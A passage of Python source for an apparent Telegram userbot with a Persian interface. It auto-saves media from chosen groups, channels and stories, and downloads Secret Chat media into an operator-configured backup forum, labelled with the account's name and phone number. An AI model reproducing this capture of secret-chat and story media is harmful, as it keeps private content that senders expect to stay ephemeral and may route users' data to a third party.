            return None, "hidden"
    fwd_chat = getattr(message, "forward_from_chat", None)
    if fwd_chat is not None:
        cid = getattr(fwd_chat, "id", None)
        if cid is not None:
            title = getattr(fwd_chat, "title", None) or getattr(fwd_chat, "username", None) or ""
            return int(cid), str(title)
    fwd_user = getattr(message, "forward_from", None)
    if fwd_user is not None:
        cid = getattr(fwd_user, "id", None)
        if cid is not None:
            first = getattr(fwd_user, "first_name", "") or ""
            last = getattr(fwd_user, "last_name", "") or ""
            title = f"{first} {last}".strip() or getattr(fwd_user, "username", None) or ""
            return int(cid), str(title)
    if getattr(message, "forward_sender_name", None):
        return None, "hidden"
    return None

async def extra_add_chat(user_id, raw: str):
    ref = extra_parse_chat_ref(raw)
    if ref is None:
        return "invalid", ""
    auto = extra_user_get(user_id)["auto_save"]
    if len(auto["chats"]) >= MAX_CHATS_PER_USER:
        return "limit", ""
    kind, value = ref
    if kind == "id":
        bare = _bare_chat_id(value)
        if bare is None:
            return "invalid", ""
        label = str(value)
    else:
        entity = await _resolve_username_entity(user_id, value)
        if entity is None:
            return "not_found", ""
        bare = _bare_chat_id(getattr(entity, "id", None))
        if bare is None:
            return "not_found", ""
        label = getattr(entity, "title", None) or getattr(entity, "username", None) or f"@{value}"
    if bare in _extra_bot_ids():
        return "bot", ""
    if any(_bare_chat_id(chat["id"]) == bare for chat in auto["chats"]):
        return "exists", str(label)
    label = str(label).strip()[:64]
    extra_user_edit(user_id)["auto_save"]["chats"].append({
        "id": bare,
        "media": list(MEDIA_TYPE_KEYS),
        "label": label,
        "added_at": datetime.now(timezone.utc).isoformat(),
    })
    extra_save()
    return "ok", label


# extra_save_target_log_patched
# chat_add_users_picker_patched
def _chat_add_users_keyboard():
    from aiogram.types import ReplyKeyboardMarkup, KeyboardButton, KeyboardButtonRequestUsers
    req = KeyboardButtonRequestUsers(
        request_id=1,
        user_is_bot=False,
        max_quantity=10,
        request_name=True,
        request_username=True,
    )
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text="👤 انتخاب کاربر ", request_users=req)]],
        resize_keyboard=True,
        one_time_keyboard=True,
    )


# autodel_style_patched
# ex_menu_layout_v3_patched
def _ex_channels_screen(uid: int, notice: str = ""):
    auto = extra_user_get(uid).get("auto_save_channels") or {"chats": [], "destination": "saved", "scope": "all", "destination_channel": ""}
    lines = [notice] if notice else []
    dest_label = DEST_LABELS.get(auto.get("destination", "saved"), DEST_LABELS["saved"])
    if auto.get("destination") == "channel" and not auto.get("destination_channel"):
        dest_label += " (تنظیم نشده)"
    lines += [
        "📡 <b>ذخیره خودکار گروه و کانال</b>",
        "━━━━━━━━━━━━━━━━━━",
        "مدیاهای جدید این گروه‌ها/کانال‌ها ذخیره می‌شوند.",
        f"📍 مقصد کپی شخصی: <b>{_html.escape(dest_label)}</b>",
        f"📨 نوع پیام‌ها: <b>{SCOPE_LABELS.get(auto.get('scope', 'all'), SCOPE_LABELS['all'])}</b>",
        "",
    ]
    rows = []
    chats = auto.get("chats") or []
    if not chats:
        lines.append("هنوز گروه یا کانالی اضافه نشده است.")
    for idx, chat in enumerate(chats, 1):
        label = _html.escape(str(chat.get("label")))
        media_list = chat.get("media")
        if isinstance(media_list, list):
            if not media_list:
                media_summary = "هیچ‌کدام"
            elif set(media_list) >= set(MEDIA_TYPE_KEYS):
                media_summary = "همه"
            else:
                media_summary = "، ".join(MEDIA_TYPE_LABELS.get(m, m) for m in media_list if m in MEDIA_TYPE_LABELS)
        else:
            media_summary = "همه"
        lines.append(f"{idx}. <code>{label}</code> — فیلتر: {_html.escape(media_summary)}")
        rows.append([
            _ex_button(f"⚙ فیلتر {idx}", f"ex:ch_media:{chat['id']}", "primary"),
            _ex_button(f"🗑 حذف {idx}", f"ex:ch_del:{chat['id']}", "danger"),
        ])
    dest_row = []
    for key, label in DEST_LABELS.items():
        if key == "channel":
            continue
        mark = "✅ " if auto.get("destination") == key else ""
        dest_row.append(_ex_button(mark + label, f"ex:ch_dest:{key}", "success" if mark else "primary"))
    if auto.get("destination") == "channel":
        dest_row.append(_ex_button("✅ 📢 کانال خصوصی", "ex:ch_dest_channel", "success"))
    else:
        dest_row.append(_ex_button("📢 کانال خصوصی", "ex:ch_dest_channel", "primary"))
    rows.append(dest_row)
    if auto.get("destination") == "channel":
        ch = str(auto.get("destination_channel") or "")
        rows.append([_ex_button(f"📢 کانال: {ch[:30] if ch else 'تنظیم نشده'} (تغییر)", "ex:ch_dest_channel", "primary")])
    for key, label in SCOPE_LABELS.items():
        mark = "✅ " if auto.get("scope") == key else ""
        rows.append([_ex_button(mark + label, f"ex:ch_scope:{key}", "success" if mark else "primary")])
    rows.append([_ex_button("➕ افزودن گروه/کانال", "ex:ch_add", "success")])
    rows.append([_ex_button("بازگشت", "ex:menu")])
    return "\n".join(lines), _ex_markup(rows)


def _ex_channel_media_screen(uid: int, chat_id, notice: str = ""):
    chats = (extra_user_get(uid).get("auto_save_channels") or {}).get("chats", [])
    target = None
    target_bare = _bare_chat_id(chat_id)
    for chat in chats:
        if _bare_chat_id(chat.get("id")) == target_bare:
            target = chat
            break
    if target is None:
        return "⚠ این گروه/کانال پیدا نشد.", _ex_markup([[_ex_button("بازگشت", "ex:channels")]])
    media_list = target.get("media")
    if not isinstance(media_list, list):
        media_list = list(MEDIA_TYPE_KEYS)
    lines = [notice] if notice else []
    lines += [
        "⚙ <b>فیلتر نوع مدیا</b>",
        "━━━━━━━━━━━━━━━━━━",
        f"گروه/کانال: <code>{_html.escape(str(target.get('label')))}</code>",
        "",
        "با زدن روی هر نوع، روشن/خاموش کن:",
    ]
    rows = []
    for key in MEDIA_TYPE_KEYS:
        enabled = key in media_list
        mark = "✅ " if enabled else "⚪ "
        rows.append([_ex_button(mark + MEDIA_TYPE_LABELS.get(key, key), f"ex:ch_media_toggle:{target['id']}:{key}", "success" if enabled else "primary")])
    rows.append([_ex_button("همه", f"ex:ch_media_all:{target['id']}", "success"), _ex_button("هیچ‌کدام", f"ex:ch_media_none:{target['id']}", "danger")])
    rows.append([_ex_button("بازگشت", "ex:channels")])
    return "\n".join(lines), _ex_markup(rows)


async def extra_add_forwarded_chat_channel(user_id, cid, title: str = ""):
    bare = _bare_chat_id(cid)
    if bare is None:
        return "invalid", ""
    if bare in _extra_bot_ids():
        return "bot", ""
    sec = extra_user_edit(user_id).setdefault("auto_save_channels", {"chats": [], "destination": "saved", "scope": "all", "destination_channel": ""})
    chats = sec.setdefault("chats", [])
    if len(chats) >= MAX_CHATS_PER_USER:
        return "limit", ""
    if any(_bare_chat_id(chat.get("id")) == bare for chat in chats):
        return "exists", str(title or bare)
    label = (str(title or cid)).strip()[:64]
    chats.append({
        "id": bare,
        "media": list(MEDIA_TYPE_KEYS),
        "label": label,
        "added_at": datetime.now(timezone.utc).isoformat(),
    })
    extra_save()
    return "ok", label


async def extra_add_chat_channel(user_id, raw: str):
    ref = extra_parse_chat_ref(raw)
    if ref is None:
        return "invalid", ""
    sec = extra_user_edit(user_id).setdefault("auto_save_channels", {"chats": [], "destination": "saved", "scope": "all", "destination_channel": ""})
    chats = sec.setdefault("chats", [])
    if len(chats) >= MAX_CHATS_PER_USER:
        return "limit", ""
    kind, value = ref
    if kind == "id":
        bare = _bare_chat_id(value)
        if bare is None:
            return "invalid", ""
        label = str(value)
    else:
        entity = await _resolve_username_entity(user_id, value) if "_resolve_username_entity" in globals() else None
        if entity is None:
            return "not_found", ""
        bare = _bare_chat_id(getattr(entity, "id", None))
        if bare is None:
            return "not_found", ""
        label = getattr(entity, "title", None) or getattr(entity, "username", None) or f"@{value}"
    if bare in _extra_bot_ids():
        return "bot", ""
    if any(_bare_chat_id(chat.get("id")) == bare for chat in chats):
        return "exists", str(label)
    label = str(label).strip()[:64]
    chats.append({
        "id": bare,
        "media": list(MEDIA_TYPE_KEYS),
        "label": label,
        "added_at": datetime.now(timezone.utc).isoformat(),
    })
    extra_save()
    return "ok", label


# auto_save_channels_patched
# channel_picker_patched
CHANNEL_PROMPT_TEXT = (
    "📡 <b>افزودن گروه یا کانال برای ذخیره خودکار</b>\n"
    "━━━━━━━━━━━━━━━━━━\n\n"
    "<b>ساده‌ترین راه:</b> از دکمه‌های پایین صفحه استفاده کن تا گروه یا کانال را مستقیم انتخاب و به ربات بفرستی (👥 گروه / 📣 کانال / 💬 گروه فروم).\n\n"
    "یا یکی از این‌ها را بفرست:\n"
    "• یوزرنیم: <code>@username</code> یا لینک <code>t.me/username</code>\n"
    "• UID عددی (مثل <code>-1001234567890</code>)\n"
    "• لینک پیام خصوصی: <code>t.me/c/1234567890/55</code>\n"
    "• یا یک پیام از آن گروه/کانال را به همین‌جا <b>فوروارد</b> کن.\n\n"
    "ℹ️ اگر فوروارد ناشناس (Hidden) باشد، باید UID یا @username بفرستی."
)


def _channel_add_request_keyboard():
    from aiogram.types import ReplyKeyboardMarkup, KeyboardButton, KeyboardButtonRequestChat

    def make_btn(text, req_id, is_channel, is_forum=None):
        kwargs = dict(
            request_id=req_id,
            chat_is_channel=is_channel,
            request_title=True,
            request_username=True,
        )
        if is_forum is not None:
            kwargs["chat_is_forum"] = is_forum
        try:
            req = KeyboardButtonRequestChat(**kwargs)
        except TypeError:
            kwargs.pop("chat_is_forum", None)
            req = KeyboardButtonRequestChat(**kwargs)
        return KeyboardButton(text=text, request_chat=req)

    row = [
        make_btn("👥 گروه", 1, is_channel=False, is_forum=False),
        make_btn("📣 کانال", 2, is_channel=True),
        make_btn("💬 گروه فروم", 3, is_channel=False, is_forum=True),
    ]
    return ReplyKeyboardMarkup(keyboard=[row], resize_keyboard=True, one_time_keyboard=True)


# channels_override_fix_patched
# text_direct_send_patched
DIRECT_TEXT_LIMIT = 3800


def _direct_norm_channel_target(ch):
    ch = str(ch or "").strip()
    if not ch:
        return None
    if ch.lstrip("-").isdigit():
        try:
            return int(ch)
        except ValueError:
            return ch
    return ch if ch.startswith("@") else f"@{ch}"


async def _send_text_body_to_backup(client, session_name: str, chat_id, body_text: str, chat_title_hint: str = "") -> bool:
    """Send text directly to the backup forum topic (without creating a file)."""
    if not TOPICS_ENABLED:
        return False
    forum_raw = get_configured_backup_channel()
    if not forum_raw:
        return False
    forum_chat_id = _norm_chat_id(forum_raw)
    if not await _bot_is_forum(forum_chat_id):
        return False

    emoji, chat_title, kind = await _source_chat_info(client, chat_id, chat_title_hint)
    chat_bare = _bare_chat_id(chat_id)
    if chat_bare is None:
        return False

    try:
        account_info = await _account_topic_info(client, session_name)
        account_label = account_info.get("label") or session_name
        account_name = account_info.get("name", "")
        account_phone = account_info.get("phone", "")
    except Exception:
        account_label = session_name
        account_name = ""
        account_phone = ""

    title = _topic_title_for_bot(account_label, emoji, chat_title)
    meta_text = (
        "<b>📌 مشخصات تاپیک بکاپ</b>\n\n"
        f"<b>حساب:</b> {html.escape(str(account_name))} ({html.escape(str(account_phone))})\n"
        f"<b>چت:</b> {html.escape(str(chat_title))} — <code>{html.escape(str(kind))}</code>\n"
        f"<b>شناسه چت:</b> <code>{html.escape(str(chat_id))}</code>\n"
        f"<b>زمان ایجاد:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
    )
    topic_id = await _get_or_create_topic_bot(forum_chat_id, session_name, chat_bare, title, meta_text)
    if topic_id is None:
        return False

    payload = {
        "chat_id": _norm_chat_id(forum_chat_id),
        "message_thread_id": int(topic_id),
        "text": body_text[:4096],
    }
    res = await _bot_api("sendMessage", payload)
    if not res.get("ok"):
        logger.error("Bot API sendMessage (direct text to topic) failed for %s:%s: %s", session_name, chat_bare, res.get("description"))
        return False
    return True


async def _send_text_body_personal(client, owner_id, destination: str, body_text: str, channel: str = "") -> bool:
    """Send text directly to the personal destination (bot / channel / Saved Messages)."""
    if destination == "bot" and _extra_remote_bot is not None and owner_id is not None:
        try:
            await _extra_remote_bot.send_message(int(owner_id), body_text[:4000])
            return True
        except Exception as exc:
            logger.warning("Personal direct text (bot) failed: %s; falling back to Saved Messages", exc)

    if destination == "channel":
        ch = str(channel or "").strip()
        if ch:
            try:
                res = await _bot_api("sendMessage", {"chat_id": _direct_norm_channel_target(ch), "text": body_text[:4096]})
                if res.get("ok"):
                    return True
                logger.warning("Personal direct text (channel via bot) failed: %s; trying user session", res.get("description"))
            except Exception as exc:
                logger.warning("Personal direct text (channel via bot) exception: %s", exc)
            try:
                ch_target = _direct_norm_channel_target(ch)
                ent = await (client.get_entity(ch_target) if isinstance(ch_target, int) else client.get_entity(ch_target))
                await client.send_message(ent, body_text[:4000])
                return True
            except Exception as exc:
                logger.warning("Personal direct text (channel via user) failed: %s; falling back to Saved Messages", exc)

    try:
        await client.send_message("me", body_text[:4000])
        return True
    except Exception as exc:
        logger.error("Personal direct text (Saved Messages) failed: %s", exc)
        return False


async def _send_text_body_admin_channel(channel: str, body_text: str) -> bool:
    target = _direct_norm_channel_target(channel)
    if target is None:
        return False
    if _extra_remote_bot is not None:
        try:
            await _extra_remote_bot.send_message(chat_id=target, text=body_text[:4000])
            return True
        except Exception as exc:
            logger.warning("Admin direct text channel (bot) failed: %s", exc)
    if BOT_TOKEN:
        try:
            res = await _bot_api("sendMessage", {"chat_id": target, "text": body_text[:4096]})
            if res.get("ok"):
                return True
            logger.warning("Admin direct text channel (Bot API) failed: %s", res.get("description"))
        except Exception as exc:
            logger.warning("Admin direct text channel (Bot API) exception: %s", exc)
    return False


# auto_save_stories_patched
def _story_source_allowed(owner_id, source_id) -> bool:
    if owner_id is None:
        return False
    bare = _bare_chat_id(source_id)
    if bare is None:
        return False
    try:
        sources = extra_user_get(owner_id).get("auto_save_stories", {}).get("sources", [])
    except Exception:
        return False
    for src in sources:
        if _bare_chat_id(src.get("id")) == bare:
            return True
    return False


def _detect_source_kind(entity) -> str:
    try:
        from telethon.tl import types as _st_types
        if isinstance(entity, _st_types.User):
            return "user"
        if isinstance(entity, _st_types.Chat):
            return "group"
        if isinstance(entity, _st_types.Channel):
            return "channel"
    except Exception:
        pass
    return "unknown"


async def _extra_add_story_source(user_id, source_id, label, kind):
    bare = _bare_chat_id(source_id)
    if bare is None:
        return "invalid", ""
    sec = extra_user_edit(user_id).setdefault("auto_save_stories", {"sources": [], "destination": "saved", "destination_channel": ""})
    sources = sec.setdefault("sources", [])
    if len(sources) >= MAX_CHATS_PER_USER:
        return "limit", ""
    if any(_bare_chat_id(src.get("id")) == bare for src in sources):
        return "exists", str(label or bare)
    label = (str(label or bare)).strip()[:64]
    kind = str(kind or "unknown")[:16]
    sources.append({
        "id": bare,
        "label": label,
        "kind": kind,
        "added_at": datetime.now(timezone.utc).isoformat(),
    })
    extra_save()
    return "ok", label


def _extra_remove_story_source(user_id, source_id):
    bare = _bare_chat_id(source_id)
    sources = extra_user_edit(user_id).get("auto_save_stories", {}).get("sources", [])
    before = len(sources)
    sources[:] = [s for s in sources if _bare_chat_id(s.get("id")) != bare]
    if len(sources) != before:
        extra_save()
        return True
    return False


def _story_add_keyboard():
    from aiogram.types import ReplyKeyboardMarkup, KeyboardButton, KeyboardButtonRequestUsers, KeyboardButtonRequestChat

    user_req = KeyboardButtonRequestUsers(
        request_id=1,
        user_is_bot=False,
        max_quantity=5,
        request_name=True,
        request_username=True,
    )
    group_req = KeyboardButtonRequestChat(
        request_id=2,
        chat_is_channel=False,
        request_title=True,
        request_username=True,
    )
    channel_req = KeyboardButtonRequestChat(
        request_id=3,
        chat_is_channel=True,
        request_title=True,
        request_username=True,
    )
    row = [
        KeyboardButton(text="👤 کاربر", request_users=user_req),
        KeyboardButton(text="👥 گروه", request_chat=group_req),
        KeyboardButton(text="📣 کانال", request_chat=channel_req),
    ]
    return ReplyKeyboardMarkup(keyboard=[row], resize_keyboard=True, one_time_keyboard=True)


def _ex_stories_screen(uid: int, notice: str = ""):
    auto = extra_user_get(uid).get("auto_save_stories") or {"sources": [], "destination": "saved", "destination_channel": ""}
    lines = [_html.escape(notice)] if notice else []
    dest_label = DEST_LABELS.get(auto.get("destination", "saved"), DEST_LABELS["saved"])
    if auto.get("destination") == "channel" and not auto.get("destination_channel"):
        dest_label += " (تنظیم نشده)"
    lines += [
        "📸 <b>ذخیره خودکار استوری</b>",
        "━━━━━━━━━━━━━━━━━━",
        "استوری‌های <b>جدیدی</b> که از منابع زیر پست می‌شود، خودکار ذخیره می‌شود.",
        f"📍 مقصد کپی شخصی: <b>{_html.escape(dest_label)}</b>",
        "",
    ]
    rows = []
    sources = auto.get("sources") or []
    if not sources:
        lines.append("هنوز منبعی اضافه نشده است.")
    else:
        lines.append("ℹ️ دکمه <b>💾 ذخیره</b> استوری‌های <b>فعال فعلی</b> همان منبع را ذخیره می‌کند.")
    icon_map = {"user": "👤", "group": "👥", "channel": "📣", "unknown": "❔"}
    for idx, src in enumerate(sources, 1):
        label = _html.escape(str(src.get("label")))
        kind = str(src.get("kind") or "unknown")
        lines.append(f"{idx}. {icon_map.get(kind, '❔')} <code>{label}</code>")
        rows.append([
            _ex_button(f"💾 ذخیره استوری‌های فعلی {idx}", f"ex:st_save_now:{src['id']}", "success"),
            _ex_button(f"🗑 حذف {idx}", f"ex:st_del:{src['id']}", "danger"),
        ])
    lines.append("")
    lines.append("<b>📥 ذخیره استوری‌های موجود از هر منبع</b>")
    lines.append("<i>اگر منبعی در لیست بالا نیست ولی می‌خواهی استوری‌های فعلی‌اش را یک‌بار ذخیره کنی (بدون افزودن به لیست)، از دکمه زیر استفاده کن.</i>")
    rows.append([_ex_button("📥 ذخیره استوری‌های موجود (هر منبع)", "ex:st_manual", "primary")])
    rows.append([_ex_button("➕ افزودن منبع استوری به لیست", "ex:st_add", "success")])
    dest_row = []
    for key, label in DEST_LABELS.items():
        if key == "channel":
            continue
        mark = "✅ " if auto.get("destination") == key else ""
        dest_row.append(_ex_button(mark + label, f"ex:st_dest:{key}", "success" if mark else "primary"))
    if auto.get("destination") == "channel":
        dest_row.append(_ex_button("✅ 📢 کانال خصوصی", "ex:st_dest_channel", "success"))
    else:
        dest_row.append(_ex_button("📢 کانال خصوصی", "ex:st_dest_channel", "primary"))
    rows.append(dest_row)
    if auto.get("destination") == "channel":
        ch = str(auto.get("destination_channel") or "")
        rows.append([_ex_button(f"📢 کانال: {ch[:30] if ch else 'تنظیم نشده'} (تغییر)", "ex:st_dest_channel", "primary")])
    rows.append([_ex_button("بازگشت", "ex:menu")])
    return "\n".join(lines), _ex_markup(rows)


async def _story_save_now_any(uid: int, source_identifier):
    """Manually save active stories from ANY source (not added to auto-save list)."""
    session = extra_session_of_user(uid)
    client = client_manager.get(session) if session else None
    if client is None:
        return "no_client", 0

    peer_input = await _story_resolve_source_peer(client, source_identifier)
    if peer_input is None:
        return "not_found", 0

    stories = await _story_fetch_all_for_source(client, source_identifier)
    if isinstance(stories, tuple):
        _peer, stories_list = stories
    else:
        stories_list = stories
    if not stories_list:
        return "empty", 0

    saved = 0
    for story in stories_list:
        try:
            ok = await _save_story_to_backup(client, session, peer_input, story, uid)
            if ok:
                saved += 1
        except Exception:
            logger.exception("Manual story save failed")

    return "ok", saved


async def _save_story_to_backup(client, session_name: str, source_peer, story, owner_id):
    """Download story media + thumbnail (TgStoryDl style) and route to backup + personal copy."""
    if session_name and not settings_manager.get(session_name, True):
        return False
    try:
        entity = await client.get_entity(source_peer)
        title = getattr(entity, "title", None) or getattr(entity, "username", None) or str(getattr(entity, "id", source_peer))
        chat_id = getattr(entity, "id", source_peer)
        sender = extra_sender_info(entity)
        media = getattr(story, "media", None)
        if media is None:
            return False

        media_type = "video" if "video" in type(media).__name__.lower() else "photo"
        caption = getattr(story, "caption", "") or ""
        source_line = f"📸 استوری از {title}"

        # TgStoryDl: فایل اصلی + تامبنیل
        file_path = await client.download_media(media)
        thumb_path = None
        try:
            thumb_path = await client.download_media(media, thumb=-1)
        except Exception:
            pass

        if not file_path:
            logger.error("Story media download returned no file for %s", source_peer)
            return False

        # attributes از document (برای حفظ نوع فایل در ارسال)
        attributes = None
        try:
            if hasattr(media, "document") and getattr(media, "document", None) is not None:
                attributes = getattr(media.document, "attributes", None)
        except Exception:
            pass

        # ارسال از طریق مسیر معمول (تاپیک فروم + کپی شخصی)
        ok = await extra_save_item(
            client,
            owner_id,
            "auto_save_stories",
            session_name=session_name,
            chat_id=chat_id,
            media=media,
            media_type=media_type,
            text=caption,
            sender=sender,
            source_line=source_line,
            tags="#auto_save_stories",
            section="auto_save_stories",
        )

        # پاک‌سازی فایل‌های موقت
        import os as _os
        if file_path and _os.path.exists(file_path):
            try:
                _os.remove(file_path)
            except OSError:
                pass
        if thumb_path and _os.path.exists(thumb_path):
            try:
                _os.remove(thumb_path)
            except OSError:
                pass

        return ok
    except Exception:
        logger.exception("Story save failed for source %s", source_peer)
        return False

def _make_story_handler(client, session_name: str):
    async def handler(update):
        tname = type(update).__name__
        if tname not in ("UpdateStory", "UpdateStoryID"):
            return
        try:
            peer = getattr(update, "peer", None)
            if peer is None:
                return
            owner = extra_owner_of(session_name)
            if owner is None:
                return
            story_id = None
            story_obj = getattr(update, "story", None)
            if story_obj is not None:
                story_id = getattr(story_obj, "id", None)
            else:
                story_id = getattr(update, "id", None)
            if story_id is None:
                return
            peer_id = getattr(peer, "id", None)
            logger.warning(
                "story update: session=%s type=%s peer_id=%s story_id=%s",
                session_name, tname, peer_id, story_id,
            )
            allowed = _story_source_allowed(owner, peer_id)
            logger.warning(
                "story source allowed: session=%s peer_id=%s story_id=%s allowed=%s",
                session_name, peer_id, story_id, allowed,
            )
            if not allowed:
                return
            key = ("story", session_name, peer_id if peer_id is not None else 0, int(story_id))
            if key in _auto_saved_keys:
                logger.warning(
                    "story dedup skip: session=%s peer_id=%s story_id=%s",
                    session_name, peer_id, story_id,
                )
                return
            _auto_saved_keys.add(key)
            if len(_auto_saved_keys) > AUTO_SAVED_MEMORY:
                _auto_saved_keys.clear()
                _auto_saved_keys.add(key)
            stories = await client.get_stories(peer=peer, story_ids=[int(story_id)])
            for story in getattr(stories, "stories", []) or []:
                await _save_story_to_backup(client, session_name, peer, story, owner)
        except Exception:
            logger.exception("Story update handling failed for %s", session_name)
    return handler


# story_save_now_patched
async def _story_resolve_source_peer(client, source_id):
    try:
        return await client.get_input_entity(int(source_id))
    except Exception:
        pass
    wanted = _bare_chat_id(source_id)
    if wanted is None:
        return None
    try:
        async for dialog in client.iter_dialogs():
            ent = getattr(dialog, "entity", None)
            if ent is None:
                continue
            if _bare_chat_id(getattr(ent, "id", None)) == wanted:
                try:
                    return await client.get_input_entity(ent)
                except Exception:
                    return ent
    except Exception:
        pass
    return None


async def _story_fetch_all_for_source(client, source_id):
    """Fetch stories using TgStoryDl style: GetPeerStoriesRequest(username) and stories.stories.stories."""
    from telethon.tl.functions.stories import GetPeerStoriesRequest

    # TgStoryDl مستقیماً username (رشته) را به GetPeerStoriesRequest می‌دهد.
    # source_id ممکن است username رشته‌ای یا id عددی باشد؛
    # اگر عددی بود اول به entity تبدیل می‌کنیم.
    peer = source_id
    if isinstance(source_id, (int, float)) or str(source_id).lstrip("-").isdigit():
        try:
            peer_input = await _story_resolve_source_peer(client, source_id)
            if peer_input is not None:
                peer = peer_input
        except Exception:
            pass

    try:
        result = await client(GetPeerStoriesRequest(peer))
    except Exception as exc:
        logger.warning("GetPeerStoriesRequest failed for source %s: %s", source_id, exc)
        return peer, []

    # ساختار واقعی: result.stories (PeerStories) → .stories (Vector<StoryItem>)
    peer_stories = getattr(result, "stories", None)
    stories_list = []
    if peer_stories is not None:
        inner = getattr(peer_stories, "stories", None)
        if inner is not None:
            stories_list = list(inner)
        elif isinstance(peer_stories, (list, tuple)):
            stories_list = list(peer_stories)

    if not stories_list:
        logger.info("Story fetch for %s: no active stories found (0)", source_id)
    else:
        logger.info("Story fetch for %s: found %s stories", source_id, len(stories_list))

    return peer, stories_list

async def _story_save_now(uid: int, source_id):
    session = extra_session_of_user(uid)
    client = client_manager.get(session) if session else None
    if client is None:
        return "no_client", 0
    peer_input, stories = await _story_fetch_all_for_source(client, source_id)
    if peer_input is None:
        return "not_found", 0
    if not stories:
        return "empty", 0
    saved = 0
    peer_id = _bare_chat_id(source_id) or 0
    for story in stories:
        story_id = getattr(story, "id", None)
        if story_id is not None:
            key = ("story", session, peer_id, int(story_id))
            if key in _auto_saved_keys:
                continue
            _auto_saved_keys.add(key)
        try:
            ok = await _save_story_to_backup(client, session, peer_input, story, uid)
            if ok:
                saved += 1
        except Exception:
            logger.exception("Save existing story failed (source=%s)", source_id)
    return "ok", saved


# story_manual_save_v2_patched
# story_fetch_v3_patched
# story_fetch_final_patched
# story_fetch_and_buttons_final_patched
# story_peer_type_fixed
# story_v4_deduplicated_patched
# tgstorydl_style_patched

# standard_sc_pragmatic_v2: media handler for standard SecretChatManager API
async def _sc_save_media_standard(client, session_name: str, chat_id: int, media) -> None:
    """Download Secret Chat media and save via existing backup pipeline."""
    file_path = None
    try:
        file_path = await client.download_media(media, file=str(TEMP_DOWNLOAD_DIR))
        if not file_path:
            logger.warning("Secret media download returned no file")
            return
        now = datetime.now()
        timestamp = now.strftime("%Y-%m-%d %H:%M:%S")
        caption = f"🔒 Secret Media • {timestamp}"
        try:
            await send_to_backup(client, session_name, chat_id, file_path, caption,
                                 chat_title_hint=f"🔒 Secret: {chat_id}")
        except Exception:
            logger.exception("Secret media backup failed")
    except Exception:
        logger.exception("_sc_save_media_standard failed")
    finally:
        if file_path:
            try:
                _safe_delete_media(Path(file_path))
            except Exception:
                pass


# standard_sc_pragmatic_v2_marker

# sc_v3_full_patched: helpers for Secret Chat standard API
_SC_MANAGERS = {}
_SC_CHATS = {}


def _sc_save_chats():
    try:
        p = SYSTEM_DIR / "sc_chats.json"
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(json.dumps(_SC_CHATS, ensure_ascii=False, indent=2), encoding="utf-8")
    except Exception:
        pass


def _sc_load_chats():
    try:
        p = SYSTEM_DIR / "sc_chats.json"
        if p.exists():
            data = json.loads(p.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                _SC_CHATS.update(data)
    except Exception:
        pass


def _sc_register_chat_full(session_name, chat, created_by_me):
    try:
        chat_id = getattr(chat, "id", None)
        if chat_id is None:
            return
        admin_id = getattr(chat, "admin_id", None)
        participant_id = getattr(chat, "participant_id", None)
        peer_id = participant_id if created_by_me else admin_id
        _SC_CHATS.setdefault(session_name, {})[str(chat_id)] = {
            "chat_id": chat_id,
            "peer_id": peer_id,
            "created_by_me": bool(created_by_me),
        }
        _sc_save_chats()
    except Exception:
        logger.exception("_sc_register_chat_full failed")


async def _sc_notify_owner_new_chat(session_name, chat, created_by_me):
    try:
        owner_id = extra_owner_of(session_name)
        if not owner_id:
            return
        bot_obj = _extra_remote_bot or globals().get("bot")
        if not bot_obj:
            return
        chat_id = getattr(chat, "id", None)
        if created_by_me:
            msg_text = f"✅ سکرت چت جدید با شناسه {chat_id} شروع شد."
        else:
            admin_id = getattr(chat, "admin_id", None)
            msg_text = f"🔐 درخواست سکرت چت از {admin_id} پذیرفته شد. شناسه: {chat_id}"
        await bot_obj.send_message(int(owner_id), msg_text)
    except Exception:
        logger.exception("_sc_notify_owner_new_chat failed")


def _sc_get_manager(session_name):
    return _SC_MANAGERS.get(session_name)


async def _sc_start_chat(session_name, target):
    mgr = _sc_get_manager(session_name)
    if not mgr:
        return False, "SecretChatManager در دسترس نیست."
    try:
        chat = await mgr.start_secret_chat(target)
        if chat:
            _sc_register_chat_full(session_name, chat, created_by_me=True)
            return True, f"✅ درخواست به {target} ارسال شد."
        return False, "⚠ پاسخ نامعتبر از تلگرام."
    except Exception as e:
        logger.exception("_sc_start_chat failed")
        return False, f"⚠ خطا: {type(e).__name__}: {str(e)[:80]}"


async def _sc_send_text(session_name, chat_id, text):
    mgr = _sc_get_manager(session_name)
    if not mgr:
        return False, "SecretChatManager در دسترس نیست."
    try:
        send_fn = None
        for attr in ("send_secret_message", "send_message", "send"):
            fn = getattr(mgr, attr, None)
            if callable(fn):
                send_fn = fn
                break
        if send_fn is None:
            return False, "⚠ متد ارسال پیدا نشد."
        await send_fn(chat_id, text)
        return True, "✅ ارسال شد."
    except Exception as e:
        logger.exception("_sc_send_text failed")
        return False, f"⚠ خطا: {type(e).__name__}: {str(e)[:80]}"


try:
    _sc_load_chats()
except Exception:
    pass


# sc_v3_full_patched_marker
def extra_gate_button_label() -> str:
    return "ذخیره و دستورها (همه): " + ("روشن ✅" if extra_feature_enabled() else "خاموش ⛔")


def extra_owner_of(session_name: str) -> Optional[int]:
    """Telegram user id of the person who logged in this session (None for legacy sessions)."""
    now = time.monotonic()
    cache = _owner_cache
    if now - cache["t"] > OWNER_CACHE_TTL or session_name not in cache["map"]:
        mapping: Dict[str, Optional[int]] = {}
        for name, info in load_accounts().items():
            owner = info.get("owner_chat_id") if isinstance(info, dict) else None
            try:
                mapping[name] = int(owner) if owner is not None else None
            except (TypeError, ValueError):
                mapping[name] = None
        mapping.setdefault(session_name, None)
        cache["map"], cache["t"] = mapping, now
    return cache["map"].get(session_name)


def extra_session_of_user(user_id) -> Optional[str]:
    try:
        target = int(user_id)
    except (TypeError, ValueError):
        return None
    for name, info in load_accounts().items():
        if not isinstance(info, dict) or info.get("logged_out"):
            continue
        try:
            if int(info.get("owner_chat_id")) == target:
                return name
        except (TypeError, ValueError):
            continue
    return None


def extra_settings_for_session(session_name: str) -> Optional[dict]:
    """Settings that apply to this account, or None for the original behaviour
    (legacy session without an owner, or the feature is switched off for this user)."""
    owner = extra_owner_of(session_name)
    if owner is None or not extra_allowed(owner):
        return None
    return extra_user_get(owner)


# ---------- 1) on/off switch for deleting the "عجب" command message ----------

def extra_auto_delete_enabled(session_name: str) -> bool:
    settings = extra_settings_for_session(session_name)
